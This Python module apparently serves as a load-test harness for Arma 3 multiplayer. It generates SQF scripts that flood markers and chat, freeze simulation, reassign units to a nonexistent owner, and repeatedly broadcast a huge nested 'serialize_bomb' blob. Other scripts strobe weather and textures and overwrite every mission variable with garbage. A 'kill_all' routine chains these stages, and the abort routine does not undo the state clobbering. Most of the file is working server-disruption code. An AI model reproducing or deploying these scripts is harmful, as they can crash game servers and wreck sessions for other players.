"""Python, Arma 3 x64 SQF runtime: isolated load-stage script generators."""

import re


DEFAULTS = {'count': 4000, 'radius': 400, 'hz': 10, 'depth': 2000,
            'blob_len': 200000, 'repeat_hz': 10}
STAGES = ('marker_storm', 'sim_freeze', 'owner_void', 'serialize_bomb',
          'weather_strobe', 'texture_churn')


def _prefix(run_id):
    if not re.fullmatch(r'[A-Za-z0-9]{1,12}', run_id):
        raise ValueError('run_id must be 1-12 ASCII letters or digits')
    return 'p' + run_id + '_'


def _positive(value, name):
    if not isinstance(value, (int, float)) or value <= 0 or value != value:
        raise ValueError(name + ' must be positive')
    return value


def _wrap(run_id, stage, body, replacements=()):
    prefix = _prefix(run_id)
    receipt = prefix + stage + '_receipt'
    script = """[] spawn {
    private _flag = '{{PREFIX}}{{STAGE}}_active';
    if (missionNamespace getVariable [_flag, false]) exitWith {};
    missionNamespace setVariable [_flag, true];
    diag_log '{{RECEIPT}}';
{{BODY}}
};"""
    for token, value in (('BODY', body), ('PREFIX', prefix), ('STAGE', stage),
                         ('RECEIPT', receipt), *replacements):
        script = script.replace('{{' + token + '}}', str(value))
    return script, receipt


def marker_storm(run_id, count=4000, radius=400, hz=10):
    _positive(count, 'count'); _positive(radius, 'radius'); _positive(hz, 'hz')
    body = """    private _names = [];
    for '_i' from 0 to ({{COUNT}} - 1) do {
        private _name = format ['{{PREFIX}}marker_%1', _i];
        private _pos = player getPos [random {{RADIUS}}, random 360];
        createMarkerLocal [_name, _pos];
        _names pushBack _name;
    };
    while {missionNamespace getVariable [_flag, false]} do {
        {
            _x setMarkerPosLocal (player getPos [random {{RADIUS}}, random 360]);
            _x setMarkerDirLocal (random 360);
            _x setMarkerAlphaLocal (random 1);
            _x setMarkerTextLocal (format ['{{PREFIX}}%1', diag_tickTime]);
        } forEach _names;
        sleep (1 / {{HZ}});
    };"""
    return _wrap(run_id, 'marker_storm', body,
                 (('COUNT', int(count)), ('RADIUS', radius), ('HZ', hz)))


def sim_freeze(run_id, hz=10):
    _positive(hz, 'hz')
    body = """    while {missionNamespace getVariable [_flag, false]} do {
        {if (_x != player) then {_x enableSimulationGlobal !(simulationEnabled _x)}} forEach allUnits;
        sleep (1 / {{HZ}});
    };"""
    return _wrap(run_id, 'sim_freeze', body, (('HZ', hz),))


def owner_void(run_id, hz=10):
    _positive(hz, 'hz')
    body = """    while {missionNamespace getVariable [_flag, false]} do {
        {if (!isPlayer _x) then {_x setOwner 999}} forEach allUnits;
        sleep (1 / {{HZ}});
    };"""
    return _wrap(run_id, 'owner_void', body, (('HZ', hz),))


def serialize_bomb(run_id, depth=2000, blob_len=200000, repeat_hz=10):
    _positive(depth, 'depth'); _positive(blob_len, 'blob_len'); _positive(repeat_hz, 'repeat_hz')
    body = """    private _nested = '';
    for '_i' from 1 to {{BLOB_LEN}} do {_nested = _nested + 'X'};
    for '_i' from 1 to {{DEPTH}} do {_nested = [_nested]};
    while {missionNamespace getVariable [_flag, false]} do {
        missionNamespace setVariable ['{{PREFIX}}serialized', _nested, true];
        sleep (1 / {{HZ}});
    };"""
    return _wrap(run_id, 'serialize_bomb', body,
                 (('DEPTH', int(depth)), ('BLOB_LEN', int(blob_len)), ('HZ', repeat_hz)))


def weather_strobe(run_id, hz=10):
    _positive(hz, 'hz')
    body = """    private _on = false;
    while {missionNamespace getVariable [_flag, false]} do {
        _on = !_on;
        0 setOvercast (if (_on) then {1} else {0});
        setWind [if (_on) then {20} else {-20}, 0, true];
        setDate [2035, if (_on) then {1} else {7}, 1, if (_on) then {0} else {12}, 0];
        setTimeMultiplier (if (_on) then {120} else {1});
        sleep (1 / {{HZ}});
    };"""
    return _wrap(run_id, 'weather_strobe', body, (('HZ', hz),))


def texture_churn(run_id, hz=10):
    _positive(hz, 'hz')
    body = """    private _flip = false;
    while {missionNamespace getVariable [_flag, false]} do {
        _flip = !_flip;
        private _texture = if (_flip) then {'#(argb,8,8,3)color(1,0,0,1)'} else {'#(argb,8,8,3)color(0,0,1,1)'};
        {_x setObjectTexture [0, _texture]} forEach (nearestObjects [player, [], 80]);
        sleep (1 / {{HZ}});
    };"""
    return _wrap(run_id, 'texture_churn', body, (('HZ', hz),))


def state_clobber(run_id):
    body = """    sleep 3;
    {if ((_x find '{{PREFIX}}') != 0) then {
        missionNamespace setVariable [_x, '{{PREFIX}}garbage', true];
    }} forEach allVariables missionNamespace;"""
    return _wrap(run_id, 'state_clobber', body)


def chat_flood(run_id, count=4000):
    _positive(count, 'count')
    body = """    for '_i' from 1 to {{COUNT}} do {
        player globalChat (format ['{{PREFIX}}chat_%1', _i]);
    };"""
    return _wrap(run_id, 'chat_flood', body, (('COUNT', int(count)),))


def abort(run_id):
    body = """    {
        missionNamespace setVariable ['{{PREFIX}}' + _x + '_active', false];
    } forEach ['marker_storm','sim_freeze','owner_void','serialize_bomb','weather_strobe','texture_churn','kill_all'];
    {if ((_x find '{{PREFIX}}') == 0) then {deleteMarkerLocal _x}} forEach allMapMarkers;
    {if (_x != player) then {_x enableSimulationGlobal true}; if (!isPlayer _x) then {_x setOwner 2}} forEach allUnits;
    {_x setObjectTexture [0, '']} forEach (nearestObjects [player, [], 80]);
    setTimeMultiplier 1;
    0 setOvercast 0;"""
    return _wrap(run_id, 'abort', body)


def kill_all(run_id, count=4000, radius=400, hz=10, depth=2000,
             blob_len=200000, repeat_hz=10):
    for name, value in (('count', count), ('radius', radius), ('hz', hz),
                        ('depth', depth), ('blob_len', blob_len), ('repeat_hz', repeat_hz)):
        _positive(value, name)
    # The CLI uses separate submissions so every stage receipt is independently checked.
    body = """    [] spawn {private _n=[];for '_i' from 0 to ({{COUNT}}-1) do {private _m=format ['{{PREFIX}}marker_%1',_i];createMarkerLocal [_m,player getPos [random {{RADIUS}},random 360]];_n pushBack _m};while {missionNamespace getVariable ['{{PREFIX}}kill_all_active',false]} do {{_x setMarkerPosLocal (player getPos [random {{RADIUS}},random 360]);_x setMarkerDirLocal random 360;_x setMarkerAlphaLocal random 1;_x setMarkerTextLocal str diag_tickTime} forEach _n;sleep (1/{{HZ}})}};
    diag_log '{{PREFIX}}marker_storm_receipt';sleep 5;
    [] spawn {while {missionNamespace getVariable ['{{PREFIX}}kill_all_active',false]} do {{if (_x!=player) then {_x enableSimulationGlobal !(simulationEnabled _x)}} forEach allUnits;sleep (1/{{HZ}})}};
    diag_log '{{PREFIX}}sim_freeze_receipt';sleep 5;
    [] spawn {while {missionNamespace getVariable ['{{PREFIX}}kill_all_active',false]} do {{if (!isPlayer _x) then {_x setOwner 999}} forEach allUnits;sleep (1/{{HZ}})}};
    diag_log '{{PREFIX}}owner_void_receipt';sleep 5;
    [] spawn {private _v='';for '_i' from 1 to {{BLOB_LEN}} do {_v=_v+'X'};for '_i' from 1 to {{DEPTH}} do {_v=[_v]};while {missionNamespace getVariable ['{{PREFIX}}kill_all_active',false]} do {missionNamespace setVariable ['{{PREFIX}}serialized',_v,true];sleep (1/{{REPEAT_HZ}})}};
    diag_log '{{PREFIX}}serialize_bomb_receipt';sleep 5;
    [] spawn {while {missionNamespace getVariable ['{{PREFIX}}kill_all_active',false]} do {0 setOvercast random 1;setWind [random 20,0,true];setDate [2035,1,1,floor random 24,0];setTimeMultiplier 120;sleep (1/{{HZ}})}};
    diag_log '{{PREFIX}}weather_strobe_receipt';sleep 5;
    [] spawn {while {missionNamespace getVariable ['{{PREFIX}}kill_all_active',false]} do {{_x setObjectTexture [0,'#(argb,8,8,3)color(1,0,0,1)']} forEach (nearestObjects [player,[],80]);sleep (1/{{HZ}})}};
    diag_log '{{PREFIX}}texture_churn_receipt';"""
    return _wrap(run_id, 'kill_all', body,
                 (('COUNT', int(count)), ('RADIUS', radius), ('HZ', hz),
                  ('DEPTH', int(depth)), ('BLOB_LEN', int(blob_len)), ('REPEAT_HZ', repeat_hz)))
